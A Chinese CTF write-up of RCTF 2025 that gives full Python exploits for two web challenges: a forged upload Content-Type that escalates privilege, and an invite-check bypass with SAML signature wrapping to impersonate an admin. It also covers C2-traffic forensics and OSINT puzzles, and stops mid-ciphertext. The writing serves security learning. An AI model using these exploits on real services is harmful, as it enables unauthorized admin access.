---
title: RCTF-2025
author: butt3rf1y
blog_name: (｡･ω･｡)Welcome~
blog_url: https://buutt3rf1y.github.io/
source_url: https://buutt3rf1y.github.io/2025/11/19/RCTF-2025
published_at: '2025-11-19'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- CTF
summary: 这次比赛没有 Android 题 qwq，还想做做 Android 题的(虽然我不会)（，已严肃学习
license: 版权归原作者所有
content_hash: sha256:9d7fa5fa1b0445183a919298a9a0de0da4066402c1b5a2df4fe8378108d701cb
---

> **原文标题**：RCTF-2025
> **作者 / 博客**：butt3rf1y（[(｡･ω･｡)Welcome~](https://buutt3rf1y.github.io/)）
> **原文链接**：<https://buutt3rf1y.github.io/2025/11/19/RCTF-2025>
> **发布日期**：2025-11-19 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

这次比赛没有 Android 题 qwq，还想做做 Android 题的(虽然我不会)（，已严肃学习

![](https://img.dkdun.cn/v1/2025/12/5fcc20b370326f5c.png)

# Web

## photographer

审计 `/index.php` 代码，这里完成了加载自动加载器 autoload.php，鉴权初始化以及路由分发，请求经过 Apache 的 `.htaccess` 重写进入该入口，随后由路由器将 URL 映射到控制器方法

```php
// public/index.php
<?php
require_once __DIR__ . '/../app/config/autoload.php';

Auth::init();

$router = new Router();

$routeLoader = require __DIR__ . '/../app/config/router.php';
$routeLoader($router);

$router->dispatch();
```

鉴权初始化关键地方在 `Auth::init()`，从会话中读取当前用户 ID 查询用户对象，这里的查询把 `user` 和 `photo` 表进行了连接，使用了 `SELECT *` 查询

```php
// app/middlewares/Auth.php
class Auth {
    private static $user = null;

    public static function init() {
        if (session_status() === PHP_SESSION_NONE) {
            session_name(config('session.name'));
            session_start();
        }

        if (isset($_SESSION['user_id'])) {
            self::$user = User::findById($_SESSION['user_id']);
        }
    }
    public static function type() {
        return self::$user['type'];
    }
}

// app/models/Photo.php
class Photo {

    public static function findById($photoId) {
        return DB::table('photo')
            ->where('id', '=', $photoId)
            ->first();
    }
}
```

这里把用户类型值与 `admin` 的值进行比较，只有已登录且用户权限等级低于 admin 才能看到 flag

```php
// public/superadmin.php

<?php
require_once __DIR__ . '/../app/config/autoload.php';

Auth::init();

$user_types = config('user_types');

if (Auth::check() && Auth::type() < $user_types['admin']) {
    echo getenv('FLAG') ?: 'RCTF{test_flag}';
}else{
    header('Location: /');
}
```

可以发现 admin=0，auditor=1，user=2

```php
// app/config/config.php

'user_types' => [
    'admin' => 0,
    'auditor' => 1,
    'user' => 2
],
```

这里的 `User::findById` 将用户表与图片表通过 `LEFT JOIN` 连接，并且使用 `SELECT *`，把两张表的所有列合并成一个关联数组，如果存在同名列，右表会覆盖左表。`user` 表有 `type`（用户角色），`photo` 表也有 `type`（图片 MIME 类型）。所以只要设置了背景图（`user.background_photo_id` 指向某张 `photo` 记录）之后，查询结果中的 `type` 字段就来自 `photo.type` 而不是 `user.type`，相当于 `user.type` 被 `photo.type` 覆盖了

```php
// app/models/User.php

class User {

    public static function findById($userId) {
        return DB::table('user')
            ->leftJoin('photo', 'user.background_photo_id', '=', 'photo.id')
            ->where('user.id', '=', $userId)
            ->first();
    }
}
```

而 `Auth::type()` 实际上读取的是图片的 `type` 字段。如果让某张图片的 `type` 变成小于 0 的值，就能拿到 flag ，图片的 `type` 是从上传接口写入的，这个接口直接把 `$_FILES['type']` 原样存进数据库，而 `$_FILES['type']` 由请求中的 `multipart/form-data` 文件分段头的 `Content-Type` 决定，完全可由客户端控制

```php
// app/controllers/PhotoController.php

$result = Photo::create([
    'user_id' => Auth::id(),
    'original_filename' => $file['name'],
    'saved_filename' => $savedFilename,
    'type' => $file['type'],
    'size' => $file['size'],
    'width' => $exifData['width'],
    'height' => $exifData['height'],
    'exif_make' => $exifData['make'],
    'exif_model' => $exifData['model'],
    'exif_exposure_time' => $exifData['exposure_time'],
    'exif_f_number' => $exifData['f_number'],
    'exif_iso' => $exifData['iso'],
    'exif_focal_length' => $exifData['focal_length'],
    'exif_date_taken' => $exifData['date_taken'],
    'exif_artist' => $exifData['artist'],
    'exif_copyright' => $exifData['copyright'],
    'exif_software' => $exifData['software'],
    'exif_orientation' => $exifData['orientation']
]);
```

图片校验函数 `isValidImage` 并不校验 `Content-Type`，它仅验证扩展名、大小以及 `getimagesize` 是否能读出基本信息。因此我们既可以上传一张合法的 PNG/JPG 文件来满足这些检查，又可以在分段头将 `Content-Type` 写成任意字符串

```php
// framework/helpers.php
function isValidImage($file) {
    $allowedExtensions = config('upload.allowed_extensions');

    $ext = strtolower(pathinfo($file['name'], PATHINFO_EXTENSION));
    if (!in_array($ext, $allowedExtensions)) {
        return false;
    }

    if ($file['size'] > config('upload.max_size')) {
        return false;
    }

    $imageInfo = @getimagesize($file['tmp_name']);
    if ($imageInfo === false) {
        return false;
    }

    return true;
}
```

因此，将文件分段头设为 `Content-Type: -1` 上传一张满足扩展名和 `getimagesize` 的合法图片，得到这张图片的 `photo_id`。然后调用 `/api/user/background` 将其设为当前用户的背景图。此时再访问 `superadmin.php`，由于 `Auth::type()` 读取的是 `photo.type` 且它是 `-1`，满足 `< admin(0)`

```python
import re
import json
import os
import sys
import subprocess
import tempfile
import urllib.parse
import random
import string

IMG_PATH = os.path.abspath("./91EEBBBCE4AD1B8477F42D4A25B6E11F.png")

BASES_DEFAULT = [
    "http://1.95.160.41:26000",
    "http://1.95.160.41:26001",
    "http://1.95.160.41:26002",
]

def run(cmd):
    return subprocess.run(cmd, shell=True, capture_output=True, text=True).stdout

def get_csrf_from_html(html):
    m = re.search(r'name="csrf_token"\s+value="([^"]+)"', html)
    return m.group(1) if m else None

def get_cookie_path(port):
    if os.name == "nt":
        return os.path.join(tempfile.gettempdir(), f"photographer_{port}.cookie")
    else:
        return f"/tmp/photographer_{port}.cookie"

def curl_get(url, cookie):
    return run(f"curl -s -b \"{cookie}\" {url}")

def curl_post_form(url, data, cookie):
    payload = urllib.parse.urlencode(data)
    return run(f"curl -s -c \"{cookie}\" -b \"{cookie}\" -X POST {url} --data \"{payload}\"")

def build_multipart_body(img_bytes, field_name="photos[]", filename="91EEBBBCE4AD1B8477F42D4A25B6E11F.png", forced_ct="-1"):
    boundary = "----TraeBoundary" + "".join(random.choice(string.ascii_letters + string.digits) for _ in range(16))
    head = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="{field_name}"; filename="{filename}"\r\n'
        f"Content-Type: {forced_ct}\r\n\r\n"
    ).encode()
    tail = f"\r\n--{boundary}--\r\n".encode()
    return boundary, head + img_bytes + tail

def curl_post_multipart(url, boundary, body_path, cookie):
    return run(
        f"curl -s -b \"{cookie}\" "
        f"-H \"Content-Type: multipart/form-data; boundary={boundary}\" "
        f"--data-binary @{body_path} {url}"
    )

def exploit_base(base):
    port = base.split(":")[-1]

    cookie = get_cookie_path(port)
    open(cookie, "a").close()

    reg_html = run(f"curl -s -c \"{cookie}\" {base}/register")
    csrf = get_csrf_from_html(reg_html)
    if not csrf:
        return base, "no csrf", None

    email = f"user123@qq.com"
    curl_post_form(f"{base}/api/register", {
        "csrf_token": csrf,
        "username": f"user123",
        "email": email,
        "password": "123456",
        "confirm_password": "123456"
    }, cookie)

    with open(IMG_PATH, "rb") as f:
        img_bytes = f.read()
    boundary, body = build_multipart_body(img_bytes, "photos[]", "91EEBBBCE4AD1B8477F42D4A25B6E11F.png", "-1")

    body_path = tempfile.mktemp(prefix="p_body_", suffix=".bin")
    with open(body_path, "wb") as fp:
        fp.write(body)

    up_json = curl_post_multipart(f"{base}/api/photos/upload", boundary, body_path, cookie)
    print("[DEBUG UPLOAD]", up_json)

    try:
        pid = json.loads(up_json)["photos"][0]["id"]
    except Exception:
        return base, "upload parse failed", None

    settings_html = curl_get(f"{base}/settings", cookie)
    csrf2 = get_csrf_from_html(settings_html)
    if not csrf2:
        return base, "settings csrf missing", None

    curl_post_form(f"{base}/api/user/background", {
        "photo_id": pid,
        "csrf_token": csrf2
    }, cookie)

    flag = curl_get(f"{base}/superadmin.php", cookie).strip()

    return base, "ok", flag

def main():
    bases = sys.argv[1:] or BASES_DEFAULT
    for base in bases:
        host, status, result = exploit_base(base)
        print(f"{host} -> {status} -> {result or '<no output>'}")

if __name__ == "__main__":
    main()
```

![](https://img.dkdun.cn/v1/2025/12/f2f490aaf4fb9eb9.png)

```dust
RCTF{h4rd_70_54y_wh37h3r_175_4_bu6_0r_4_f347ur3}
```

## auth

这道题是通过注册漏洞+断签名攻击，将用户的 SAMLResponse 包装成管理员身份

身份提供方 idp: <http://auth.rctf.rois.team/>

服务提供方 sp: <http://auth-flag.rctf.rois.team:26000/>

```python
┌──────────┐   register(type=0x10)   ┌──────────────┐
│Attacker  │ ─────────────────────→  │   IDP        │
└──────────┘                         └──────────────┘
        │                                │
        │     login + get SAMLResponse   │
        └──────────────────────────────→ │
                                         │
        attacker obtains signed SAMLResponse
                     │
                     ▼
           attacker modifies XML:
        + add fake admin assertion
        + keep original signature
        + SAML wrapping attack
                     │
                     ▼
      send forged SAMLResponse to SP
                     │
                     ▼
             get FLAG as admin
```

审计代码发现只在 `parseInt(type)==0` 时才检查邀请码，用 `type=0x10` 可以绕过进行注册，并且 `samlController.idpInitiatedSSO/sso` 还要求 `req.session.userType == 0`，虽然绕过了注册但用户实际存储的 type 不为 0

```js
// idp-portal/src/controllers/authController.js
const { username, email, password, type, invitationCode, displayName, department } = req.body;
if (parseInt(type) === 0) {
    if (!invitationCode || invitationCode !== config.getInviteCode()) {
        return res.render('register', {
            title: 'User Registration',
            errors: [{ msg: 'Invalid invitation code' }],
            formData: req.body
        });
    }
}

// idp-portal/src/controllers/samlController.js
static async idpInitiatedSSO(req, res) {
    const { serviceId } = req.params;

    if (!req.session || !req.session.userId) {
        return res.redirect(`/login?serviceId=${serviceId}`);
    }

    if (req.session.userType !== 0) {
        return res.status(403).render('error', {
            title: 'Access Denied',
            message: 'You do not have permission to access this service. Please contact the administrator to invite you to register.',
            user: req.user
        });
    }
```

SP 的 `/admin` 接口会检查会话中的 `email` 是否等于 `admin@rois.team`

```python
// sp-flag/app.py

@app.route('/admin')
def admin():
    if 'email' not in session:
        return redirect(url_for('saml_login'))

    if session.get('email') != 'admin@rois.team':
        return render_template('error.html', error='Insufficient permissions, admin access only'), 403

    return render_template_string(os.getenv("FLAG","RCTF{test_flag}"))
```

触发 IDP 发回的 SAMLResponse，串联两份 Assertion 并把其中一个的 NameID 改成 admin 后再提交给 SP

参考战队师傅的脚本

```python
import base64
import random
import re
import string
import sys
import urllib.request
import urllib.parse
import http.cookiejar

IDP_BASE = "http://auth.rctf.rois.team"
SP_BASE = "http://auth-flag.rctf.rois.team:26000"

def make_opener():
    cj = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    opener.addheaders = [("User-Agent", "Mozilla/5.0 (saml-exploit)")]
    return opener

def random_string(length=8):
    return "".join(random.choice(string.ascii_lowercase) for _ in range(length))

def register_invited_user(opener, username, email, password):
    data = urllib.parse.urlencode(
        {
            "type": "0x10",  # bypass invite check, but stored as type=0 in MySQL
            "invitationCode": "",
            "username": username,
            "email": email,
            "password": password,
            "confirmPassword": password,
            "displayName": username,
            "department": "IT",
        }
    ).encode()

    url = f"{IDP_BASE}/register"
    resp = opener.open(url, data=data, timeout=10)
    body = resp.read().decode("utf-8", errors="ignore")

    print("[+] Register status:", resp.getcode(), "URL:", resp.geturl())

    if "User Registration" in body and "alert-error" in body:
        print("[!] Registration appears to have failed")
        print(body[:300])
        return False

    return True

def login(opener, username, password):
    data = urllib.parse.urlencode(
        {
            "username": username,
            "password": password,
        }
    ).encode()

    url = f"{IDP_BASE}/login"
    resp = opener.open(url, data=data, timeout=10)
    body = resp.read().decode("utf-8", errors="ignore")
    print("[+] Login status:", resp.getcode(), "URL:", resp.geturl())

    if "Invalid username or password" in body:
        print("[!] Login failed")
        return False

    return True

def get_legit_saml_response(opener):
    url = f"{IDP_BASE}/saml/idp/Flag"
    resp = opener.open(url, timeout=10)
    html = resp.read().decode("utf-8", errors="ignore")
    print("[+] IdP-initiated SSO status:", resp.getcode(), "URL:", resp.geturl())

    if "Access Denied" in html or "do not have permission" in html:
        print("[!] No permission to access SAML service")
        print(html[:300])
        return None

    m = re.search(r'name="SAMLResponse"\s+value="([^"]+)"', html)
    if not m:
        print("[!] Could not find SAMLResponse in HTML. Snippet:")
        print(html[:500])
        return None

    saml_response = m.group(1)
    print("[+] Extracted SAMLResponse length:", len(saml_response))
    return saml_response

def build_malicious_saml_response(orig_b64):
    try:
        xml = base64.b64decode(orig_b64).decode("utf-8", errors="ignore")
    except Exception as e:
        print("[!] Failed to decode original SAMLResponse:", e)
        return None

    start = xml.find("<saml:Assertion")
    if start == -1:
        print("[!] No <saml:Assertion> found in SAML response")
        return None

    end = xml.find("</saml:Assertion>", start)
    if end == -1:
        print("[!] Unterminated <saml:Assertion>")
        return None
    end += len("</saml:Assertion>")

    assertion_xml = xml[start:end]

    # Remove the signature from the copied assertion (we keep it only on the original one)
    assertion_no_sig = re.sub(
        r"<ds:Signature.*?</ds:Signature>",
        "",
        assertion_xml,
        flags=re.S,
    )

    # Change NameID to admin email
    assertion_admin = re.sub(
        r"(<saml:NameID[^>]*>)(.*?)(</saml:NameID>)",
        r"\1admin@rois.team\3",
        assertion_no_sig,
        count=1,
        flags=re.S,
    )

    # Remove ID attribute to avoid conflicts and signing
    assertion_admin = re.sub(r'\sID="[^"]+"', "", assertion_admin, count=1)

    # Insert malicious assertion before the original one
    manipulated_xml = xml[:start] + assertion_admin + xml[start:]

    new_b64 = base64.b64encode(manipulated_xml.encode("utf-8")).decode("ascii")
    return new_b64

def send_to_sp(saml_response_b64):
    opener_sp = make_opener()

    data = urllib.parse.urlencode(
        {
            "SAMLResponse": saml_response_b64,
        }
    ).encode()

    url = f"{SP_BASE}/saml/acs"
    resp = opener_sp.open(url, data=data, timeout=10)
    body = resp.read().decode("utf-8", errors="ignore")
    final_url = resp.geturl()

    print("[+] Final URL after ACS:", final_url)
    print("[+] Response body (first 500 chars):")
    print(body[:500])

    m_flag = re.search(r"(RCTF\\{[^}]+\\})", body)
    if m_flag:
        print("[+] FLAG:", m_flag.group(1))
    else:
        print("[!] FLAG pattern not found in response")

def main():
    username = "evil_" + random_string()
    email = f"{username}@example.com"
    password = "Password123!"

    print("[*] Using username:", username)

    opener = make_opener()

    # 1) Register user with crafted type
    if not register_invited_user(opener, username, email, password):
        return 1

    # 2) New opener (fresh session) and login so userType comes from DB (type=0)
    opener = make_opener()
    if not login(opener, username, password):
        return 1

    # 3) Get legitimate SAMLResponse for this user
    legit_b64 = get_legit_saml_response(opener)
    if not legit_b64:
        return 1

    # 4) Build malicious wrapped SAMLResponse with NameID=admin@rois.team
    evil_b64 = build_malicious_saml_response(legit_b64)
    if not evil_b64:
        return 1

    print("[+] Built malicious SAMLResponse, length:", len(evil_b64))

    # 5) Send to SP and print flag
    send_to_sp(evil_b64)

    return 0

if __name__ == "__main__":
    sys.exit(main())
```

拿到 flag

```erlang-repl
RCTF{4re_you_really_an_administrator??!!}
```

# Misc

## Signin

把 score 改大

![](https://img.dkdun.cn/v1/2025/12/738c9dc739a68cc3.png)

```erlang-repl
RCTF{W3lc0m3_T0_RCTF_2025!!!}
```

## Shadows of Asgard

### Challenge 1: The Merchant’s Mask

```pgsql
What is the name of the company Loki used as camouflage on his C2 server's front page?
```

看 http 流量包

![](https://img.dkdun.cn/v1/2025/12/d9846f4823047f0f.png)

```
渊恒科技
```

### Challenge 2: The Parasite’s Nest

```applescript
Identify the complete file path where Loki's C2 agent was running.
```

查看带有 png 的流量包，有 aeskey 和 iv 和 data

![](https://img.dkdun.cn/v1/2025/12/b989e85fd408b737.png)

aes 直接解密

```python
import json
import base64
import ast
from Crypto.Cipher import AES

body = {
    "agentId": "vf3d665af4a0ebc4",
    "aesKey": "WzUsMTM5LDI0NSwyMjAsMjMxLDQ2LDIzNCwxNDYsMjQ4LDIxMSwyLDIxMywyLDE2NSw5OCwxMTgsMTAzLDE2MiwzLDE1MCw0LDUzLDE3OSwxOTQsODQsMjA3LDQ1LDI0NSw4OCwxNzksMTkzLDEwMV0=",
    "aesIV": "WzEyNCwyMzIsMjU0LDE5LDI1MCw0OSw1MCw4MywyMjksMjQ0LDI4LDIyMiw4MywzMywyMDIsNl0=",
    "data": "N2M3N2ZlN2ExYTdhZGMxY2E3MmZhMzY4MzgxMjUxMjQ5ZDZlYjAwNDQwZWJhYmQ2ZDc4MTVkMjE2OTVmMjAwNzRkY2JmYjgwYmExZTVjMjc5ZWY1NzZhNTQxMTU2YTQxZGI0NjQ3MGNlYTIzMDVkOTFlNDcxN2MyMTljNGQwNWJhYjRlMGQ5Zjg1MTA5MDNmZGQyNTM1M2ZjODI5NmY3MjgxYTEyODNkODIzMDQ1Y2NkYTI4MDI3OTc2NTljNzUzNzI0M2U0MmRhMTQ4MGY4ZDg0ZWQ2YTRjMDA1MjUyNWRjYWIwMDk2M2MyODA1MGJmNTEzNjA2NzNhODdiOTNiZDg1NTNkNWU3NDMzMjk3YmRkNTRiOTQyMjJjZDUzMzg3NzIwMmYwNTU0MDNiMjRlODU5NzkwY2Q5MzliYTZjNGVmMDNjMTkzYTU0Zjc3NTUyY2MyYzJhOThlMmI3NDhmZWViZGY0ZDc5YTM5YzBkZGFlZjUyMzVmZjY4YWYxM2Y0NjFiYTkzMTAwMjhhODY3NWEzOGNiNGU3MTc0YmY1Y2QwYzY4YzdiOGE5NjczMGNlMTEyMGJjNWRjNWQ3ZDNiNGY0NTkxMzc1MGRiNzJiZjQ3NzU5YWQwNGRiOWQxYTBlYjlhMzRmOGZlNDZmMDM5OGI1YWI5YWMzMDBiZTlkNmU1MTA4ZTM1ZWQ2YTRiYTA1MTJmNjJkMjM1YTc1YzQyMWJhZThhMmNlN2IwNmI0YjA1NDA0OTNmNGVhM2ZjMTc2"
}

aesKey_b64 = body["aesKey"]
aesIV_b64 = body["aesIV"]

key_str = base64.b64decode(aesKey_b64).decode()
iv_str = base64.b64decode(aesIV_b64).decode()

key_list = ast.literal_eval(key_str)
iv_list = ast.literal_eval(iv_str)

key = bytes(key_list)
iv = bytes(iv_list)

data_b64 = body["data"]

cipher_hex_bytes = base64.b64decode(data_b64)
cipher_hex_str = cipher_hex_bytes.decode()

cipher_bytes = bytes.fromhex(cipher_hex_str)

cipher = AES.new(key, AES.MODE_CBC, iv)
plain_padded = cipher.decrypt(cipher_bytes)

pad_len = plain_padded[-1]
plain = plain_padded[:-pad_len]

print(plain)
```

解出来一些信息

```cmd
b'{"systemInfo":{"hostname":"DESKTOP-EO5QI9P","username":"dell","osType":"Windows_NT","osRelease":"10.0.17763","platform":"win32","arch":"x64","PID":6796,"Process":"C:\\\\Users\\\\dell\\\\Desktop\\\\Microsoft VS Code\\\\Code.exe","IP":["192.168.77.134"],"mode":"egress"},"timestamp":1763017667381}'
```

路径

```cmd
C:\\Users\\dell\\Desktop\\Microsoft VS Code\\Code.exe
```

### Challenge 3: The Hidden Rune

```livecodeserver
What is the taskId for the pwd command that Loki executed?
```

一个一个提取流量包里的 PNG 数据带入上面的脚本 data 中解密，加密字段如下

```cmd
MmE2ZGY1ZWJiY2UwODM1OTFmOWJkMjEyNWExNDc1MGNlYTNlYzM5NThmOGNkNjNiZDUxOGJlYzBjODZkZjE3YTAzMjk3MWM1NDVmNjE1ZTY4OGJlNTM4OTgwOTFmYmY2NDczZGIzM2ZlYTZiYjFmOWJiMjBjYjIxNTYzNWViM2I2NzBlZDQxMzNhMGI1OTU2NmNhMGY2YTkyMzBmMDdkZA==
```

解密为

```cmd
b'{"command":"pwd","outputChannel":"o-1xk645wxtri","taskId":"c0c6125e"}'
```

taskid

```llvm
c0c6125e
```

### Challenge 4: The Forge of Time

```ada
When was Thor's C: drive created?
```

密文

```cmd
ZTdhYmFmMmI5MWJhYzhiNDc0NTA4NTUxNmJjMjI0MDI2MzdkNDc0NmY3MGU5ZmE5ZDk2NjgzZWNkM2Y5Y2NjODZmMzJhNGUxYWZhNDc5ZjJmYmU0NzNlMmU2OTAyNDcwMGE0OTJkMTNkZjMwN2FjNmM3ZWZhYmJiZDU4MjRkNzg2ODYwOTM3YWJkMmIyYTVjMTJiMGZhODJjZDAyZWQ4YmFhNjdiNzJkN2YyN2QwYjM2YTY3MzQxYWVhMDNhNGQ4ZDQ3Y2Y4NWNkOWZiMzZiMTU0ZDk5ZjM2ZmI4ZWE5ZTg5OGEwNmNiMjE5ZGExNzdlZGE1MGYwYmE4NjE0YjNhMzdlMzkwMTEyZGE1NDI2MGIwNGQwMThjM2NmOTc2Y2QyYzdhNWM0ZjM1NzI1OGUzNDMyNWY1N2Y0MDNmYzE0YTA=
```

解密

```cmake
b'Drive: C:\nCreated: Fri Sep 14 2018 23:09:26 GMT-0700 (Pacific Daylight Time)\nModified: Wed Nov 12 2025 22:52:43 GMT-0800 (Pacific Standard Time)\n---\n'
```

答案

```apache
2018-09-14 23:09:26
```

### Challenge 5: Raven’s Ominous Gift

```cmake
What secret message did Loki hide in the file he uploaded?
```

有一段数据解出来发现保存了 flllllag.txt 文件

```cmd
b'File saved to C:\\Users\\dell\\Desktop\\Microsoft VS Code\\fllllag.txt (43 bytes)'
```

对 png 内密文解密

```cmd
M2EyODkyNWFmM2U2MDhlNzJmYjM5ZjA0Zjg2OWYzYTg3YzM1MTNkYzJmZjFmOGJkM2I4ODQwZjE4ZjFhN2E1ZjRhMTM0OWRlNzFmNGU5NjgzZGE4YjE1Y2E5OTE2MWJlODVjYWE0MjNjZGUxMzI4NWM0ZjUyODk0OWE1NWY4YzlmZTc5Mzg2N2U4YTlmM2NlOTczMTQ5NGI0MzVmMmI4MzEwM2ZjMTc5YWY5ODc4MTc3ZjFiMmQwNjcyMzYwNWI4ZWQzZDI0NTZiMDYyODgwM2JiNjAxNDYzZWI5MjFiN2I1NjUwZjY1ZWVmZGEwNzY3MjAwZjVjMmQzNzJlMzQwNGI0M2NiNWFiOTY4MTE4OTUxYjI4YzY5M2I0MmRiNmYyZGZmNzFiN2UxNWMzNWFjZjA4OTQ1ZDQ0MTRmNTY5ZTkwZWM4NDcyZWFlZDE5ZDE3ZjZmODc0NGM4Y2JkOGMyODE0OGUxMDdmMTQzM2NhOWUwYzYzODJlNWVlNzYzODBjY2ZjMGQ0YjhlZDE2MTY3NDJmMDU3MWYzYmM0MmQ1ZjVkMjY4ZTFhM2ZiNDU3OTEzMTJkZTlmNTRjZTFkMjU2OTdiODZmYjExZTM1MWY4MWIwNzliOGRmZjA3ZGQ3ZDhmYzAyZDRkZDY4NjNkNDk5ZDE3ZmRkYTg1NzBkMjMxODNkMzU3N2M5OTcwYjE1YjU5YWZkMzNiYjM2NDVhZDE1Yw==
```

解密为

```json
{"outputChannel":"o-2ggeq7qpt2u","taskId":"shell-upload-1763017722153","fileId":"dd45c631-ec19-40b1-aa1b-e3dea35d21ae","filePath":"C:\\\\Users\\\\dell\\\\Desktop\\\\Microsoft VS Code\\\\fllllag.txt","fileData":"UkNURnt0aGV5IGFsd2F5cyBzYXkgUmF2ZW4gaXMgaW5hdXNwaWNpb3VzfQ=="}
```

base 解码

```applescript
RCTF{they always say Raven is inauspicious}
```

最终 flag

```dust
RCTF{Wh3n_Th3_R4v3n_S1ngs_4sg4rd_F4lls_S1l3nt}
```

## Speak Softly Love

### Challenge 1: Video ID

```kotlin
Even with the limited hardware of that era, this small player could still produce surprisingly gentle melodies. Please help me locate the ID of the original upload of this piece.
```

截图谷歌识图搜索，youtube 视频就是

![](https://img.dkdun.cn/v1/2025/12/e245699904e189ca.png)

[https://www.youtube.com/watch?v=8ssDGBTssUI，ID](https://www.youtube.com/watch?v=8ssDGBTssUI%EF%BC%8CID) 为 v 的值

```
8ssDGBTssUI
```

### Challenge 2: Code Revision

```applescript
The developer behind it has quietly maintained his corner of the net for many years. Please help me locate the version entry in the author's own code history where he introduced a safeguard to prevent endless "soft error" loops caused by missing playlist items.
```

要提交 Code revision 代码修订号，根据视频下的信息找到 svn://svn.mateusz.fr/dosmid

从 SVN 仓库检出源码查看修订记录

```bash
svn checkout svn://svn.mateusz.fr/dosmid dosmid-svn
cd dosmid-svn
svn log
```

这里的 soft errors

![](https://img.dkdun.cn/v1/2025/12/11db459387c1616b.png)

```
r178
```

### Challenge 3: Name-pronunciation URL

```vim
The developer has quietly maintained his corner of the net for many years. Please help me locate the full URL that points to the recording in which he pronounces his own name.
```

点 here it is

![](https://img.dkdun.cn/v1/2025/12/20d3f80629f8630c.png)

```
https://mateusz.viste.fr/mateusz.ogg
```

### Challenge 4: Donation address

```smali
The developer has quietly maintained his corner of the net for many years — a place filled with personal tools, archived ideas, and even a way to show appreciation if his work ever brought you something valuable. Please help me locate the address he published for donations in digital currency.
```

查找捐赠地址，这里有一个 gopherspace node，访问

![](https://img.dkdun.cn/v1/2025/12/7194c6f7430fe8b2.png)

```bash
lynx gopher://gopher.viste.fr
```

![](https://img.dkdun.cn/v1/2025/12/1d0299bd1af81bef.png)

找到地址

![](https://img.dkdun.cn/v1/2025/12/21e86b9c8b4c8712.png)

```
16TofYbGd86C7S6JuAuhGkX4fbmC9QtzwT
```

拿到 flag

```gcode
RCTF{wh3n_8086_s4ng_s0f7ly_0f_l0v3}
```

## Wanna Feel Love

### Challenge 1

```applescript
She only wanted to sing, but her voice was hidden in silence. What is this email trying to tell you? Look beyond what you hear — seek the whispers in the shadows, the comments that were never meant to be seen.
```

给了一个邮箱文件，outlook 打开可以发现还有一个 challenge.xm 文件

![](https://img.dkdun.cn/v1/2025/12/0413779a9b5f18da.png)

一个垃圾邮件的隐写，[https://www.spammimic.com/decode.cgi，这个网站可以解密](https://www.spammimic.com/decode.cgi%EF%BC%8C%E8%BF%99%E4%B8%AA%E7%BD%91%E7%AB%99%E5%8F%AF%E4%BB%A5%E8%A7%A3%E5%AF%86)

```vhdl
Don't just listen to the sound; this file is hiding an 'old relic.' Try looking for the 'comments' that the player isn't supposed to see.
```

### Challenge 2

```livecodeserver
She wants to tell you something, encoded in melodies. Within the digital symphony, her true voice emerges. What is the hidden message found in the XM file? The words she longed to sing, the feeling she wanted to share.
```

需要给出 xm 里面藏有的信息，用 OpenMPT 打开在 Samples5 的 Feel 波可以看到像条形码一样的

![](https://img.dkdun.cn/v1/2025/12/d751a77c5059d06a.png)

二进制转化，黑色 0 红色 1

```dns
01001001 00100000 01000110 01100101 01100101 01101100 00100000 01000110 01100001 01101110 01110100 01100001 01110011 01110100 01101001 01100011 00100000 01101000 01100101 01111001 01101000 01100101 01111001 01101000 01100101 01111001
```

解密出来为

```css
I Feel Fantastic heyheyhey
```

### Challenge 3

```mipsasm
She just feels love, and her legend once spread across YouTube. Her song touched hearts, but the original video on the YouTube platform has been removed — deleted, re-uploaded, distorted, like memories fading with time. Through the fragments of public records, find where her voice first echoed: the original video ID, upload date (YYYY-MM-DD), and the one who first shared her song.
```

搜索字符串能找到这种东西，有点哈人

![](https://img.dkdun.cn/v1/2025/12/54558ff3cd853320.png)

找到信息链接

```http
https://archive.org/details/youtube-rLy-AwdCOmI
```

![](https://img.dkdun.cn/v1/2025/12/35f8a0e857737075.png)

```apache
id：rLy-AwdCOmI
data：2009-04-15
uploader：Creepyblog
```

### Challenge 4

```applescript
Her creator captured her voice, preserved in a 15-minute audio/video DVD. She only wanted to sing, and he gave her that chance. If you wish to purchase her album, to hear her songs of love, which link should you visit? After purchasing, who is the sender? And what is the actual creation year when these musical compositions first came to life?
```

找购买她 DVD 的链接，询问 AI 可以找到

![](https://img.dkdun.cn/v1/2025/12/41a53fc474987d7d.png)

gpt 有点傻，sender 分析错了，但在给的链接里面找到了，<https://yitzilitt.medium.com/the-story-behind-i-feel-fantastic-tara-the-singing-android-and-john-bergeron-fc83de9e8f36>

![](https://img.dkdun.cn/v1/2025/12/8316f85e6da89ab0.png)

```bash
purchase link：https://androidworld.com/prod68.htm
sender：Chris Willis
Creation Year：2004
```

### Challenge 5

```livecodeserver
Some called her creator a murderer, others said he built her out of love. She only wanted to sing. She wants to tell you. She just feels love. The truth lies in older archives — an obituary, a quiet memorial, where the story of her creator rests in digital silence. Find the developer's digital grave. (URL, no trailing slash)
```

找数字墓地，评论区有个网页

![](https://img.dkdun.cn/v1/2025/12/692c6b276e449b4c.png)

跳转到

```http
https://www.findagrave.com/memorial/63520325/john-louis-bergeron
```

最终 flag

```gcode
RCTF{sh3_ju5t_f33ls_l0v3_thr0ugh_w1r3s_4nd_t1m3}
```

## Asgard Fallen Down

### Challenge 1: The First Command

```vim
After successfully infiltrating Thor's machine, Loki's agent came to life. Like all beginnings, the first action reveals intent.

Hidden among thousands of scanning requests and server responses, Loki issued his opening move—the first command that set his plan in motion.

Question: What was the first command Loki executed after his agent established connection?

Flag Format: complete_command (The exact command Loki sent to the agent)
```

和前面的流量包加密方式相同，AES 加密，key 和 iv 在 html 中

![](https://img.dkdun.cn/v1/2025/12/6ace9f88f3f06ddd.png)

在请求包数据中密文，两次 base64 解码

```cmd
TUdZeU9HVXdabVl4T0dFd1pXWmxObU5oWVRNellqWm1PV0ZtWkdFM1lqa3hNRGd5TldJNVptWTNZMk16TVRkaFpqUXpZbVExWVRRMlpUUXpOVGN4Tm1ZelkySTNOREUxWmpWak1UZ3dNRGd3Tm1NMU1tUTVaakEzTmpZelpHTmlNREE0T0dJMk9HUTJPVGhpT0RZMk5HSXpNV1kyT0RRMU1UY3dZVGt5TkdNNE1XRmhZakk1TXpka016TTJaRGMyWmpjMk5ETXlZMlk0WlRaa01EVXlZZz
```

